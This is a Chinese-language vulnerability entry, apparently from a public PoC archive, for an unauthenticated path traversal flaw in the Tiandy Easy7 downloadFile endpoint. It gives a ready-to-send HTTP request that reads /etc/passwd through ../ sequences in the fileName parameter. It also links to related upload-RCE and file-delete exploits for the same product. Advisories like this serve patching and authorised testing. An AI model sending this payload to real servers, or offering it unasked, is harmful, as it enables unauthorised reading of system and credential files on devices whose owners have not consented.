---
title: 天地伟业 Easy7 /Easy7/rest/file/downloadFile 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/FE9KNF_nb1F3f7d3mEKTPhNzLFyxAgjF3M7OlHzbsfqUPtiKaDSYGa4jXsfcmTE-DOaKKR9C2gHPJ0ah4tEDrSjP-5NsvXFwFYDFGgK2HwnqE26jDjhonaY
references:
- https://mrxn.net/jswz/easy7-rest-file-downloadFile.html
- https://mrxn.net/jswz/easy7-rest-file-download-fileread.html
- https://www.gm7.org/archives/25794
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/jswz/easy7-rest-file-uploadFile-rce.html
- https://mrxn.net/jswz/easy7-rest-file-deleteFile.html
---

# 天地伟业 Easy7 /Easy7/rest/file/downloadFile 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FE9KNF_nb1F3f7d3mEKTPhNzLFyxAgjF3M7OlHzbsfqUPtiKaDSYGa4jXsfcmTE-DOaKKR9C2gHPJ0ah4tEDrSjP-5NsvXFwFYDFGgK2HwnqE26jDjhonaY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

天地伟业 Easy7 的/Easy7/rest/file/downloadFile接口对fileName参数未做安全过滤，攻击者可通过构造../路径穿越字符，无需登录即可读取服务器任意文件。

## PoC

```http
GET /Easy7/rest/file/downloadFile?fileName=/../../../../../../../../etc/passwd HTTP/1.1
```

独立文件：[`pocs/2026/2026_天地伟业-easy7-easy7-rest-file-downloadfile-文件读取漏洞.http`](../../pocs/2026/2026_天地伟业-easy7-easy7-rest-file-downloadfile-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-file-downloadFile.html
- https://mrxn.net/jswz/easy7-rest-file-download-fileread.html
- https://www.gm7.org/archives/25794
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/jswz/easy7-rest-file-uploadFile-rce.html
- https://mrxn.net/jswz/easy7-rest-file-deleteFile.html
